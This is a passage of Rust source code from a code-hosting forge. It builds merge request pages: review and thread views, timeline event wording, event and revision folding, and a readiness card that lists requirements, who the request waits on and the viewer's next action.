    (!parts.is_empty()).then(|| parts.join(", "))
}

struct ReviewItem {
    id: String,
    reviewer: Who,
    /// "approved", "requested changes", or "reviewed".
    verdict: &'static str,
    icon: &'static str,
    revision: i32,
    body_html: MarkupHtml,
    body_empty: bool,
    created: Time,
    /// Made stale by later changes.
    stale: bool,
    /// An approval leaving the decision to this user or team: the
    /// reviewer's claim, which never counts.
    deferred: Option<String>,
}

/// One line of a thread's code snippet: number, text, part of the anchor.
struct SnippetLine {
    no: String,
    text: String,
    anchored: bool,
}

struct ThreadCommentView {
    id: String,
    author: Who,
    /// A pending reply that resolves its thread when the review is
    /// submitted.
    resolves: bool,
    bot: bool,
    html: MarkupHtml,
    /// Nothing besides the suggestion.
    html_empty: bool,
    pending: bool,
    created: Time,
    suggestion: Option<SuggestionView>,
    /// A finding's message: plain text, never rendered as Markdown.
    text: Option<String>,
}

/// A suggestion block of a line comment: the lines it replaces and its
/// text, and whether the viewer can apply it now.
struct SuggestionView {
    old: Vec<String>,
    new: Vec<String>,
    /// Why it can't be applied (outdated, removed lines); `None` if it can.
    blocked: Option<&'static str>,
    can_apply: bool,
}

/// A review thread in the conversation.
struct ThreadItem {
    id: String,
    /// "g.txt, line 5"; `None` for a thread on the whole merge request.
    location: Option<String>,
    outdated: bool,
    /// A finding left unresolved on an earlier revision.
    stale: bool,
    /// Marked addressed: whether its lines changed since.
    addressed_check: Option<bool>,
    /// Carried from this earlier revision.
    from: Option<i32>,
    revision: i32,
    snippet: Vec<SnippetLine>,
    /// For a thread on a brief: the field's text as it was, quoted in
    /// place of a code snippet.
    brief_quote: Option<String>,
    resolved: bool,
    resolved_by: Option<String>,
    /// Who marked it addressed while it's open (bots do; a person
    /// resolves it).
    addressed_by: Option<String>,
    comments: Vec<ThreadCommentView>,
    can_resolve: bool,
    /// The open merge request proposing an instruction change from it:
    /// its number and page.
    lesson_mr: Option<(i32, String)>,
    /// Where to propose one, for those who may.
    propose_lesson: Option<String>,
    /// The viewer started it or wrote in it.
    mine: bool,
    /// "Finding from lint (warning)" for a status's annotation.
    finding: Option<String>,
}

/// How a finding thread names where it came from.
fn finding_label(f: &slath_db::mr_findings::Finding) -> String {
    format!("Finding from {} ({})", f.context, f.severity)
}

enum TimelineView {
    Thread(ThreadItem),
    Comment(CommentView),
    Event(EventView),
    Revision(RevisionView),
    Review(ReviewItem),
    /// Consecutive quiet events in one line: the one actor (if one), the
    /// summary after their name, and the events.
    Group(Option<Who>, String, Vec<EventView>),
    /// Consecutive revisions pushed by the same bot, nothing between them.
    Iterations(IterationGroup),
}

struct IterationGroup {
    pusher: Who,
    first: i32,
    last: i32,
    /// Compares the revision before the group with its last one.
    compare_href: Option<String>,
    revisions: Vec<RevisionView>,
}

/// Folds runs of two or more consecutive revisions by the same bot into
/// one entry, moving the "new since your review" position along.
fn fold_iterations(
    items: Vec<TimelineView>,
    since_at: &mut Option<usize>,
    compare: impl Fn(i32, i32) -> String,
) -> Vec<TimelineView> {
    let mut out: Vec<TimelineView> = Vec::new();
    let mut run: Vec<RevisionView> = Vec::new();
    let mut new_since = None;
    let flush = |run: &mut Vec<RevisionView>, out: &mut Vec<TimelineView>| match run.len() {
        0 => {}
        1 => out.push(TimelineView::Revision(run.remove(0))),
        _ => {
            let revisions = std::mem::take(run);
            let (first, last) = (revisions[0].seq, revisions[revisions.len() - 1].seq);
            out.push(TimelineView::Iterations(IterationGroup {
                pusher: revisions[0].pusher.clone(),
                first,
                last,
                compare_href: (first > 1).then(|| compare(first - 1, last)),
                revisions,
            }));
        }
    };
    for (i, item) in items.into_iter().enumerate() {
        if *since_at == Some(i) {
            flush(&mut run, &mut out);
            new_since = Some(out.len());
        }
        match item {
            TimelineView::Revision(r)
                if r.bot && run.last().is_none_or(|p| p.pusher == r.pusher) =>
            {
                run.push(r);
            }
            other => {
                flush(&mut run, &mut out);
                match other {
                    TimelineView::Revision(r) if r.bot => run.push(r),
                    other => out.push(other),
                }
            }
        }
    }
    flush(&mut run, &mut out);
    if since_at.is_some() {
        *since_at = new_since;
    }
    out
}

/// Folds runs of two or more quiet events into one expandable line,
/// moving the "new since your review" position along.
fn fold_events(items: Vec<TimelineView>, since_at: &mut Option<usize>) -> Vec<TimelineView> {
    let mut out: Vec<TimelineView> = Vec::new();
    let mut run: Vec<EventView> = Vec::new();
    let mut new_since = None;
    let flush = |run: &mut Vec<EventView>, out: &mut Vec<TimelineView>| match run.len() {
        0 => {}
        1 => out.push(TimelineView::Event(run.remove(0))),
        n => {
            let actors: std::collections::BTreeSet<&str> =
                run.iter().map(|e| e.actor.text()).collect();
            // One actor leads with their name; several are counted.
            let (lead, who) = if actors.len() == 1 {
                (Some(run[0].actor.clone()), "changed".to_owned())
            } else {
                (None, format!("{} people changed", actors.len()))
            };
            let mut what: Vec<&str> = Vec::new();
            for e in run.iter() {
                let w = match e.icon {
                    "tag" => "labels",
                    "user" => "assignees",
                    "flag" => "the milestone",
                    _ => "reviewers",
                };
                if !what.contains(&w) {
                    what.push(w);
                }
            }
            let summary = format!("{who} {} · {n} events", what.join(" and "));
            out.push(TimelineView::Group(lead, summary, std::mem::take(run)));
        }
    };
    for (i, item) in items.into_iter().enumerate() {
        if *since_at == Some(i) {
            flush(&mut run, &mut out);
            new_since = Some(out.len());
        }
        match item {
            TimelineView::Event(e) if e.quiet => run.push(e),
            other => {
                flush(&mut run, &mut out);
                out.push(other);
            }
        }
    }
    flush(&mut run, &mut out);
    if since_at.is_some() {
        *since_at = new_since;
    }
    out
}

/// [`numbers_words`] of a list in an event's data.
fn numbers_in(list: Option<&serde_json::Value>, more: u64) -> String {
    let list = list.and_then(serde_json::Value::as_array).into_iter();
    let numbers = list.flatten().filter_map(serde_json::Value::as_i64);
    numbers_words(&numbers.collect::<Vec<_>>(), more)
}

/// `!7, !9 and 3 more`, for `numbers` and `more` of them; empty without any.
pub(super) fn numbers_words(numbers: &[i64], more: u64) -> String {
    const SHOWN: usize = 5;
    let shown = numbers.iter().take(SHOWN);
    let mut words: Vec<String> = shown.map(|n| format!("!{n}")).collect();
    let hidden = u64::try_from(numbers.len() - words.len()).unwrap_or_default();
    if more + hidden > 0 {
        words.push(format!("{} more", more + hidden));
    }
    let Some(last) = words.pop() else {
        return String::new();
    };
    if words.is_empty() {
        return last;
    }
    format!("{} and {last}", words.join(", "))
}

/// What was tested in the merge queue, if that were several merge requests
/// as one commit, or other projects have landed between that and the merge.
fn tested_words(data: &serde_json::Value) -> String {
    let mut words = String::new();
    let with = numbers_in(data.get("tested_with"), 0);
    if !with.is_empty() {
        words = format!(", tested together with {with}");
    }
    let Some(tested) = data.get("tested") else {
        return words;
    };
    let more = tested.get("more").and_then(serde_json::Value::as_u64);
    let others = numbers_in(tested.get("others"), more.unwrap_or_default());
    if !others.is_empty() {
        let commit = tested.get("tested_oid").and_then(serde_json::Value::as_str);
        let commit = short(commit.unwrap_or_default());
        words = format!("{words}, tested as {commit} before {others} landed in other projects");
    }
    words
}

fn event_view(e: slath_db::issues::Event) -> Option<EventView> {
    let str_of = |k: &str| {
        e.data
            .get(k)
            .and_then(serde_json::Value::as_str)
            .unwrap_or("")
            .to_owned()
    };
    let (icon, text) = match e.kind.as_str() {
        "closed" => (
            "git-pull-request-closed",
            match CloseReason::parse(&str_of("reason")) {
                Ok(why) => format!("closed this: {}", why.words()),
                Err(_) => "closed this".to_owned(),
            },
        ),
        "accepted" => (
            "check",
            if e.data["trusted"] == true {
                "accepted this, and the next ones of its author".to_owned()
            } else {
                "accepted this".to_owned()
            },
        ),
        "reopened" => ("git-pull-request", "reopened this".to_owned()),
        "merged" if str_of("strategy") == "external" => (
            "git-merge",
            format!("merged this by pushing to {}", str_of("target")),
        ),
        "merged" if str_of("policy") == "one_maintainer" => (
            "git-merge",
            "merged this under the one-maintainer policy".to_owned(),
        ),
        "merged" => ("git-merge", format!("merged this{}", tested_words(&e.data))),
        "changes_landed" => {
            let ids: Vec<String> = e
                .data
                .get("changes")
                .and_then(serde_json::Value::as_array)
                .map(|a| {
                    a.iter()
                        .filter_map(serde_json::Value::as_str)
                        .map(|id| id.chars().take(8).collect())
                        .collect()
                })
                .unwrap_or_default();
            let what = format!(
                "{} {}",
                if ids.len() == 1 { "change" } else { "changes" },
                ids.join(", ")
            );
            let target = str_of("target");
            (
                "git-merge",
                // Landed in Slath, with a strategy; else by a push.
                match e.data.get("strategy").and_then(serde_json::Value::as_str) {
                    Some(how) => format!(
                        "landed {what} into {target} ({}{}){}; the rest is still open",
                        strategy_label(how).to_lowercase(),
                        if str_of("policy") == "one_maintainer" {
                            ", under the one-maintainer policy"
                        } else {
                            ""
                        },
                        tested_words(&e.data)
                    ),
                    None => format!("pushed {what} to {target}; the rest is still open"),
                },
            )
        }
        "plan_submitted" | "plan_approved" => (
            "list-todo",
            super::issues::plan_event_text(&e.kind, &e.data),
        ),
        "rest_not_rebased" => (
            "triangle-alert",
            format!(
                "couldn't rebase the rest of the stack onto {}: the branch moved meanwhile. Update the branch with a rebase to drop what landed",
                str_of("target")
            ),
        ),
        "possibly_landed" => (
            "triangle-alert",
            format!(
                "pushed commit {} to {}: change {} possibly landed with modifications (the commit names it, but its changes differ)",
                str_of("commit").chars().take(10).collect::<String>(),
                str_of("target"),
                str_of("change").chars().take(8).collect::<String>()
            ),
        ),
        "draft" => (
            "git-pull-request-draft",
            "marked this as a draft".to_owned(),
        ),
        "ready" => (
            "git-pull-request",
            "marked this as ready for review".to_owned(),
        ),
        "attention_released" => (
            "users",
            "asked the reviewers: the required checks passed".to_owned(),
        ),
        "source_deleted" => (
            "git-branch",
            "deleted the source branch, which closed this".to_owned(),
        ),
        "source_restored" => ("git-branch", "restored the source branch".to_owned()),
        "ci_run_trusted" => {
            let revision = e.data.get("revision").and_then(serde_json::Value::as_i64);
            let which = revision.map_or("this".to_owned(), |seq| format!("revision {seq}"));
            ("shield", format!("let CI run {which} as trusted"))
        }
        "reviewed_after_landing" => {
            let files = |key| e.data.get(key).and_then(serde_json::Value::as_i64);
            let (viewed, total) = (files("files_viewed"), files("files_total"));
            let (viewed, total) = (viewed.unwrap_or(0), total.unwrap_or(0));
            let text = format!("reviewed this after it landed ({viewed} of {total} files viewed)");
            ("eye", text)
        }
        "reverted" => {
            let is_part = e.data.get("part").and_then(serde_json::Value::as_bool);
            let what = match is_part {
                Some(true) => "a part of this",
                _ => "this",
            };
            // The merge request or the commit follows as a link.
            let text = match e.data.get("merge_request") {
                Some(n) if n.is_i64() => format!("reverted {what} with"),
                _ => format!("reverted {what} in"),
            };
            ("history", text)
        }
        "auto_merge_set" => (
            "clock",
            format!(
                "set this to merge when ready ({})",
                strategy_label(&str_of("strategy")).to_lowercase()
            ),
        ),
        "auto_merge_cancelled" => (
            "clock",
            match str_of("reason").as_str() {
                "push" => "cancelled merging when ready by pushing a new revision".to_owned(),
                "closed" => "cancelled merging when ready by closing this".to_owned(),
                "failed" => format!("couldn't merge this when ready: {}", str_of("detail")),
                "no_permission" => {
                    "cancelled merging when ready: its setter can no longer merge".to_owned()
                }
                _ => "cancelled merging when ready".to_owned(),
            },
        ),
        "queued" => (
            "list-ordered",
            format!("added this to the merge queue for {}", str_of("target")),
        ),
        "dequeued" => (
            "list-ordered",
            match str_of("reason").as_str() {
                "manual" => "took this out of the merge queue".to_owned(),
                "push" => "took this out of the merge queue by pushing a new revision".to_owned(),
                "closed" => "took this out of the merge queue by closing it".to_owned(),
                _ => format!("took this out of the merge queue: {}", str_of("detail")),
            },
        ),
        "branch_updated" if str_of("method") == "rebase" => (
            "refresh-cw",
            format!(
                "updated the branch by rebasing it onto {}",
                str_of("target")
            ),
        ),
        "branch_updated" => (
            "refresh-cw",
            format!("updated the branch by merging {} into it", str_of("target")),
        ),
        "maintainer_edits_allowed" => (
            "pencil",
            "allowed edits by maintainers of this repository".to_owned(),
        ),
        "maintainer_edits_disallowed" => (
            "pencil",
            "stopped allowing edits by maintainers of this repository".to_owned(),
        ),
        // Agreed again: the source isn't named, since it may have been
        // renamed since it became private.
        "source_published" if str_of("source").is_empty() => (
            "eye",
            format!(
                "confirmed that new commits from the source, a {} repository, become readable here",
                str_of("visibility")
            ),
        ),
        "source_published" => (
            "eye",
            format!(
                "confirmed that the commits of {}, a {} repository, become readable here",
                str_of("source"),
                str_of("visibility")
            ),
        ),
        "review_requested" if str_of("as") == "owner" => (
            "eye",
            format!("requested a review from {} as an owner", str_of("user")),
        ),
        "review_requested" => ("eye", format!("requested a review from {}", str_of("user"))),
        "review_request_removed" => (
            "user",
            format!("removed the review request for {}", str_of("user")),
        ),
        "approvals_carried" => (
            "circle-check",
            format!(
                "kept earlier approvals: revision {} has the same patches",
                e.data
                    .get("revision")
                    .and_then(serde_json::Value::as_i64)
                    .unwrap_or(0)
            ),
        ),
        // An approval that an older release kept, found stale after the
        // upgrade to one that compares versions more strictly.
        "approvals_stale" if e.data.get("recheck").is_some() => (
            "history",
            format!(
                "made earlier approvals{} stale: checked again after an upgrade of Slath, revision {} did more than rebase",
                e.data
                    .get("changes")
                    .and_then(serde_json::Value::as_array)
                    .map(|a| {
                        let ids: Vec<&str> =
                            a.iter().filter_map(serde_json::Value::as_str).collect();
                        format!(
                            " of {} {}",
                            if ids.len() == 1 { "change" } else { "changes" },
                            ids.join(", ")
                        )
                    })
                    .unwrap_or_default(),
                e.data
                    .get("revision")
                    .and_then(serde_json::Value::as_i64)
                    .unwrap_or(0)
            ),
        ),
        "approvals_stale" if e.data.get("changes").is_some() => {
            let ids: Vec<&str> = e
                .data
                .get("changes")
                .and_then(serde_json::Value::as_array)
                .map(|a| a.iter().filter_map(serde_json::Value::as_str).collect())
                .unwrap_or_default();
            (
                "history",
                format!(
                    "made earlier approvals of {} {} stale: revision {} changed {}",
                    if ids.len() == 1 { "change" } else { "changes" },
                    ids.join(", "),
                    e.data
                        .get("revision")
                        .and_then(serde_json::Value::as_i64)
                        .unwrap_or(0),
                    if ids.len() == 1 {
                        "its patch"
                    } else {
                        "their patches"
                    }
                ),
            )
        }
        "approvals_stale" => (
            "history",
            format!(
                "made earlier approvals stale: revision {} changed the patches",
                e.data
                    .get("revision")
                    .and_then(serde_json::Value::as_i64)
                    .unwrap_or(0)
            ),
        ),
        "change_split" => (
            "git-commit-horizontal",
            format!(
                "split a commit into the new change {}",
                short(&str_of("change"))
            ),
        ),
        "change_joined" => (
            "git-commit-horizontal",
            format!(
                "attached a commit to the change {}",
                short(&str_of("change"))
            ),
        ),
        "change_resolved" => (
            "git-commit-horizontal",
            format!(
                "chose the change {} for a commit with conflicting IDs",
                short(&str_of("change"))
            ),
        ),
        "renamed" => (
            "pencil",
            format!(
                "changed the title from “{}” to “{}”",
                str_of("from"),
                str_of("to")
            ),
        ),
        "accountable_taken" => (
            "user",
            "took responsibility for this merge request".to_owned(),
        ),
        "accountable_offered" => (
            "user",
            format!(
                "offered responsibility for this merge request to {}",
                str_of("user")
            ),
        ),
        "accountable_accepted" => (
            "user",
            format!(
                "accepted responsibility for this merge request from {}",
                str_of("user")
            ),
        ),
        "accountable_declined" => (
            "user",
            "declined responsibility for this merge request".to_owned(),
        ),
        "accountable_withdrawn" => ("user", format!("withdrew the offer to {}", str_of("user"))),
        "labeled" => ("tag", format!("added the label {}", str_of("label"))),
        "unlabeled" => ("tag", format!("removed the label {}", str_of("label"))),
        "assigned" => ("user", format!("assigned {}", str_of("user"))),
        "unassigned" => ("user", format!("unassigned {}", str_of("user"))),
        "milestoned" => (
            "flag",
            format!("added this to the milestone {}", str_of("milestone")),
        ),
        "demilestoned" => (
            "flag",
            format!("removed this from the milestone {}", str_of("milestone")),
        ),
        _ => return None,
    };
    let system = matches!(
        e.kind.as_str(),
        "approvals_carried" | "approvals_stale" | "attention_released" | "dequeued"
    );
    let quiet = matches!(
        e.kind.as_str(),
        "labeled"
            | "unlabeled"
            | "assigned"
            | "unassigned"
            | "milestoned"
            | "demilestoned"
            | "review_requested"
            | "review_request_removed"
    );
    Some(EventView {
        quiet,
        icon,
        actor: match e.actor {
            Some(n) => Who::Account(n),
            None if system => Who::Slath,
            None => Who::Deleted,
        },
        text,
        link: None,
        created: e.created_at.into(),
    })
}

fn whole_reason(r: Option<&str>) -> Option<&'static str> {
    match r? {
        "unrelated-histories" => Some("the branches have no common history"),
        "empty" => Some("it has no commits of its own"),
        "too-many-commits" => Some("it has too many commits to show one by one"),
        "merge-commits" => Some("it contains merge commits"),
        _ => Some("of how its history looks"),
    }
}

/// Files that make an agent or editor run something: the first ones, and
/// how many more there are.
struct AgentConfig {
    paths: Vec<String>,
    more: usize,
}

impl AgentConfig {
    const SHOWN: usize = 3;

    fn new(changed: &[Vec<u8>], facts: Option<&Facts>) -> Option<Self> {
        // The facts leave files out of a diff that's too large, but also
        // have what the repository adds to the class.
        let known = changed.iter().filter(|path| is_agent_config(path));
        let known = known.map(|path| String::from_utf8_lossy(path).into_owned());
        let classes = facts.into_iter().flat_map(|facts| &facts.classes);
        let class = classes.filter(|class| class.class == AGENT_CONFIG);
        let own = class.flat_map(|class| class.paths.iter().cloned());
        let paths: BTreeSet<String> = known.chain(own).collect();
        let more = paths.len().saturating_sub(Self::SHOWN);
        let paths: Vec<_> = paths.into_iter().take(Self::SHOWN).collect();
        (!paths.is_empty()).then_some(Self { paths, more })
    }
}

/// What every merge request page shows above its tabs.
struct MrHeading {
    mr: MergeRequest,
    /// Whether the viewer gets notifications about it; `None` when signed
    /// out.
    watching: Option<bool>,
    source: String,
    /// The change a change source is named by, shown instead of the branch.
    source_change: Option<String>,
    icon: &'static str,
    state: &'static str,
    state_text: &'static str,
    created: Time,
    perms: MrPerms,
    /// The source branch still exists.
    source_exists: bool,
    can_push: bool,
    /// The readiness card: what to decide, and the viewer's next step.
    card: Card,
    /// The Facts panel: what would land, as the merge box sees it.
    facts: Option<super::facts::Panel>,
    /// A fork source head push protection held back.
    held: Option<HeldView>,
    /// New commits in a less visible source aren't taken over.
    waits: Option<WaitsView>,
    /// Changes land on its target through a merge queue.
    has_queue: bool,
    /// Its place in there.
    queue: Option<super::merge_queue::QueuePlace>,
    /// `ns/name` of a fork source.
    source_repo: Option<String>,
    /// The viewer may turn edits by maintainers on or off.
    can_set_edits: bool,
    /// The viewer is accountable and may hand it over.
    can_hand_over: bool,
    /// What it changes that an agent or editor may run in a checkout.
    agent_config: Option<AgentConfig>,
    /// Copy-paste commands that check the merge request out.
    git_checkout: String,
    jj_checkout: String,
    /// A fork merge request whose `mr/<n>` the viewer doesn't fetch yet:
    /// the form that adds it, instead of commands that wouldn't work.
    checkout_form: Option<String>,
    /// Whose commands to show first.
    tool: super::repos::ToolChoice,
    /// The current revision's commits and changed files, for the tabs
    /// (empty before the first revision).
    commits: String,
    files: String,
    /// The viewer is the repository's one maintainer, the policy applies,
    /// and it's their own merge request: they may review it themselves.
    alone: bool,
    /// The viewer is accountable for a bot's work here and may record
    /// their review of it.
    bot_review: bool,
}

/// Why new commits in a less visible source aren't taken over.
struct WaitsView {
    /// Whoever agreed to publish them can't push to the source any more;
    /// otherwise nobody has agreed since it became less visible.
    access_ended: bool,
    /// The viewer may agree.
    may_agree: bool,
}

/// A held-back fork source on the merge request page.
struct HeldView {
    head: String,
    /// The viewer may allow findings.
    may_allow: bool,
    incomplete: Option<String>,
    findings: Vec<HeldFindingView>,
}

struct HeldFindingView {
    place: String,
    description: String,
    rule: String,
    excerpt: String,
    /// The allowance page for this finding, if the viewer may allow it.
    allow: Option<String>,
}

/// The one primary action of a merge request page, for this viewer.
struct NextAction {
    label: &'static str,
    icon: &'static str,
    /// A link (`#anchor` or a page), or a form posting `field=value`.
    href: Option<String>,
    form: Option<(String, &'static str, &'static str)>,
}

/// The readiness card (Weave: ReadinessCard).
struct Card {
    headline: String,
    reason: String,
    /// `done`, `waiting`, or `blocking`.
    tone: &'static str,
    action: Option<NextAction>,
    rows: Vec<slath_service::mr_reviews::Requirement>,
    /// Timeline entries by others since the viewer's last review.
    since: Option<usize>,
    mergeable: bool,
    /// The source contains the target's head.
    up_to_date: bool,
    /// Files no counting approver had viewed when approving (at most
    /// [`UNVIEWED_MAX`]).
    unviewed: Vec<String>,
    /// Show all of them, not the first [`UNVIEWED_SHOWN`].
    all_unviewed: bool,
    /// The conversation's merge box with all of them.
    unviewed_href: String,
    /// The areas of the owners requirement, for its row.
    owner_areas: Vec<slath_service::owners::OwnerArea>,
    /// Required checks that don't apply here, each with why: one folded
    /// row, so a monorepo's many checks don't crowd the card.
    skipped: Vec<String>,
    /// Checks that passed only when they ran again: a fact that blocks
    /// nothing.
    passed_later: Vec<super::StatusRow>,
    /// Whom it waits on, oldest first (Weave: WaitChip).
    waiting: Vec<WaitChip>,
    /// The review tiers of the protection, the most demanding first, and
    /// the one that applies, for the tier row's ladder.
    tier_ladder: Vec<(String, bool)>,
}

/// One party a merge request waits on, with how long as words and as a
/// bar against the repository's last reminder age.
struct WaitChip {
    name: String,
    href: String,
    author: bool,
    /// "3 days".
    wait: String,
    /// How full the bar is, 0 to 100.
    fill: u8,
    /// Where the earlier reminder ages fall on the bar, 0 to 100.
    ticks: Vec<u8>,
    /// Past the last reminder age.
    overdue: bool,
}

/// The parties of `waiting`, each with its bar: the time waited against
/// the last of `ages` (a week without reminders).
fn wait_chips(
    waiting: &[slath_service::waiting::WaitingOn],
    ages: &[i16],
    now: time::OffsetDateTime,
) -> Vec<WaitChip> {
    let last = ages.last().map_or(7.0, |d| f64::from(*d));
    let pct = |days: f64| (days / last * 100.0).clamp(0.0, 100.0).round() as u8;
    waiting
        .iter()
        .map(|w| {
            let days = (now - w.since).as_seconds_f64() / 86_400.0;
            let href = match w.name.split_once('/') {
                Some((org, team)) if w.team.is_some() => format!("/{org}/-/teams/{team}"),
                _ => format!("/{}", w.name),
            };
            WaitChip {
                name: w.name.clone(),
                href,
                author: w.kind == "author",
                wait: slath_service::waiting::waited(w.since, now),
                fill: pct(days),
                ticks: ages
                    .iter()
                    .take(ages.len().saturating_sub(1))
                    .map(|d| pct(f64::from(*d)))
                    .collect(),
                overdue: days >= last,
            }
        })
        .collect()
}

impl Card {
    /// Says that it waits in the merge queue of its target, or offers that
    /// instead of merging.
    fn queued(&mut self, has_queue: bool, place: Option<&super::merge_queue::QueuePlace>) {
        if let Some(place) = place {
            self.headline = place.headline.clone();
            self.reason = place.reason();
            self.tone = "waiting";
            self.action = None;
        } else if let Some(action) = self.action.as_mut().filter(|a| a.icon == "git-merge")
            && has_queue
        {
            action.label = "Add to queue";
            action.icon = "list-ordered";
        }
    }

    /// A requirement keeps a row of its own while it isn't met, or when it
    /// has evidence to open (unviewed files, owner areas); the other met
    /// ones fold into one row.
    fn own_row(&self, r: &slath_service::mr_reviews::Requirement) -> bool {
        r.tone != "done"
            || (r.key == "approvals" && !self.unviewed.is_empty())
            || (r.key == "owners" && !self.owner_areas.is_empty())
            || (r.key == "tier" && !self.tier_ladder.is_empty())
    }

    /// How many requirements aren't met yet, for the merge box's link up
    /// to the card's rows.
    fn missing(&self) -> usize {
        self.rows.iter().filter(|r| r.tone != "done").count()
    }

    /// The met requirements folded into one row.
    fn met(&self) -> Vec<&slath_service::mr_reviews::Requirement> {
        self.rows.iter().filter(|r| !self.own_row(r)).collect()
    }

    /// The folded row's words: "All 6 requirements are met" or "4 of 6
    /// requirements met".
    fn met_summary(&self) -> String {
        let (met, all) = (self.met().len(), self.rows.len());
        if met == all {
            format!(
                "All {all} requirement{} met",
                if all == 1 { " is" } else { "s are" }
            )
        } else {
            format!("{met} of {all} requirements met")
        }
    }

    /// The requirement strip (Weave: ReadinessStrip): one segment per
    /// requirement, met first, then waiting, then blocking, as
    /// `(tone, x, width)` in a 100-wide box with a gap between segments.
    fn strip(&self) -> Vec<(&'static str, f64, f64)> {
        const GAP: f64 = 1.5;
        let n = self.rows.len();
        if n < 2 {
            return Vec::new();
        }
        #[allow(clippy::cast_precision_loss)] // a handful of requirements
        let width = (100.0 - GAP * (n - 1) as f64) / n as f64;
        let mut tones: Vec<&'static str> = ["done", "waiting", "blocking"]
            .into_iter()
            .flat_map(|t| {
                self.rows
                    .iter()
                    .filter(move |r| r.tone == t)
                    .map(move |_| t)
            })
            .collect();
        tones.extend(
            self.rows
                .iter()
                .filter(|r| !matches!(r.tone, "done" | "waiting" | "blocking"))
                .map(|_| "waiting"),
        );
        tones
            .into_iter()
            .enumerate()
            .map(|(i, t)| {
                #[allow(clippy::cast_precision_loss)]
                let x = i as f64 * (width + GAP);
                (
                    t,
                    (x * 100.0).round() / 100.0,
                    (width * 100.0).round() / 100.0,
                )
            })
            .collect()
    }

    /// The folded row of the checks that don't apply: "Not required here:
    /// ci/db, ci/web".
    fn skipped_summary(&self) -> String {
        let names: Vec<&str> = self
            .skipped
            .iter()
            .filter_map(|r| r.split_once(": ").map(|(c, _)| c))
            .collect();
        format!("Not required here: {}", names.join(", "))
    }

    /// The files not viewed by an approver that the card names.
    fn unviewed_shown(&self) -> &[String] {
        // "and 1 more" would take the place of the one file it hides.
        if self.all_unviewed || self.unviewed.len() <= UNVIEWED_SHOWN + 1 {
            &self.unviewed
        } else {
            &self.unviewed[..self.unviewed.len().min(UNVIEWED_SHOWN)]
        }
    }

    /// How many of them the card leaves out.
    fn unviewed_more(&self) -> usize {
        self.unviewed.len() - self.unviewed_shown().len()
    }
}

/// How many files not viewed by an approver the card names before "and N
/// more" (all of them when only one more is left), and how many the full
/// list holds.
const UNVIEWED_SHOWN: usize = 5;
const UNVIEWED_MAX: usize = 500;

/// Who the viewer is to this merge request, for choosing the next step.
struct Viewer {
    author: bool,
    edit: bool,
    merge: bool,
    review: bool,
    push: bool,
    /// The viewer may update the source branch with the target.
    update: bool,
    /// The viewer's approval or request for changes counts now.
    reviewed: bool,
    /// Approvals nobody can give, and the viewer may turn on the
    /// one-maintainer policy that would let the author's review count:
    /// the protection settings page.
    enable_policy: Option<String>,
    /// Nobody is accountable, and the viewer may take responsibility.
    take: bool,
    /// The viewer may accept a merge request from outside.
    triage: bool,
}

fn card(
    m: &MergeRequest,
    mut mb: Mergeability,
    v: &Viewer,
    since: Option<usize>,
    base: &str,
) -> Card {
    let (skipped, rows): (Vec<_>, Vec<_>) = std::mem::take(&mut mb.requirements)
        .into_iter()
        .partition(|r| r.tone == "skipped");
    mb.requirements = rows;
    let skipped: Vec<String> = skipped.into_iter().map(|r| r.reason).collect();
    let link = |label, icon, anchor: &str| {
        Some(NextAction {
            label,
            icon,
            href: Some(format!("{base}{anchor}")),
            form: None,
        })
    };
    let up_to_date = mb.up_to_date;
    let mut unviewed = mb
        .coverage
        .as_ref()
        .map(|c| c.unviewed.clone())
        .unwrap_or_default();
    unviewed.truncate(UNVIEWED_MAX);
    let unviewed_href = format!("{base}?files=unviewed#readiness");
    let owner_areas = mb
        .owners
        .as_ref()
        .map(|o| o.areas.clone())
        .unwrap_or_default();
    // The tier says how much review the changes need, so it keeps a row
    // of its own with the ladder of tiers, the applied one filled.
    let tier_ladder: Vec<(String, bool)> = mb
        .tier
        .as_ref()
        .filter(|t| t.ladder.len() > 1)
        .map(|t| t.ladder.iter().map(|n| (n.clone(), *n == t.name)).collect())
        .unwrap_or_default();
    let done = |headline: String, reason: String, action| Card {
        headline,
        reason,
        tone: "done",
        action,
        rows: Vec::new(),
        since,
        mergeable: false,
        up_to_date,
        unviewed: unviewed.clone(),
        all_unviewed: false,
        unviewed_href: unviewed_href.clone(),
        owner_areas: owner_areas.clone(),
        skipped: skipped.clone(),
        waiting: Vec::new(),
        passed_later: Vec::new(),
        tier_ladder: tier_ladder.clone(),
    };
    match m.state.as_str() {
        "merged" => {
            return done(
                "Merged".to_owned(),
                format!("Merged into {}.", m.target_branch),
                None,
            );
        }
        "closed" => {
            return Card {
                tone: "waiting",
                ..done(
                    "Closed".to_owned(),
                    "It won't be merged unless it's reopened.".to_owned(),
                    None,
                )
            };
        }
        _ => {}
    }
    if mb.mergeable {
        let action = if v.merge {
            link("Merge", "git-merge", "#merge-form")
        } else {
            None
        };
        let reason = if v.merge {
            "Every requirement is met.".to_owned()
        } else {
            "Every requirement is met; someone with write access can merge it.".to_owned()
        };
        return Card {
            rows: mb.requirements,
            mergeable: true,
            ..done("Ready to merge".to_owned(), reason, action)
        };
    }
    let first = mb
        .requirements
        .iter()
        .find(|r| r.tone == "blocking")
        .or_else(|| mb.requirements.iter().find(|r| r.tone == "waiting"))
        .cloned();
    let Some(r) = first else {
        return Card {
            rows: mb.requirements,
            ..done("Not ready".to_owned(), String::new(), None)
        };
    };
    let (tone, headline) = slath_service::mr_reviews::readiness_summary(m, &mb);
    let action = match r.key {
        "accountable" if v.take => Some(NextAction {
            label: "Take responsibility",
            icon: "user",
            href: None,
            form: Some((format!("{base}/accountable"), "step", "take")),
        }),
        "ai_disclosure" if v.edit && (v.author || m.attention != "triage") => {
            link("Disclose AI involvement", "bot", "/disclosure")
        }
        "triage" if v.triage => Some(NextAction {
            label: "Accept",
            icon: "check",
            href: None,
            form: Some((format!("{base}/accept"), "trust", "")),
        }),
        "draft" | "iterating" if v.edit => Some(NextAction {
            label: "Mark as ready",
            icon: "git-pull-request",
            href: None,
            form: Some((format!("{base}/draft"), "draft", "false")),
        }),
        "approvals" | "changes_requested" | "sensitive_paths" | "accountable_review"
            if v.review && !v.reviewed =>
        {
            link("Review", "eye", "#review-form")
        }
        "approvals" if v.enable_policy.is_some() => Some(NextAction {
            label: "Turn on the one-maintainer policy",
            icon: "settings",
            href: v.enable_policy.clone(),
            form: None,
        }),
        "approvals" | "sensitive_paths" if v.edit => link("Ask for review", "users", "#reviewers"),
        "conflicts" if v.push || v.author => link("Resolve conflicts", "terminal", "#conflicts"),
        "identity" if v.push || v.author => {
            link("Choose changes", "git-commit-horizontal", "/changes")
        }
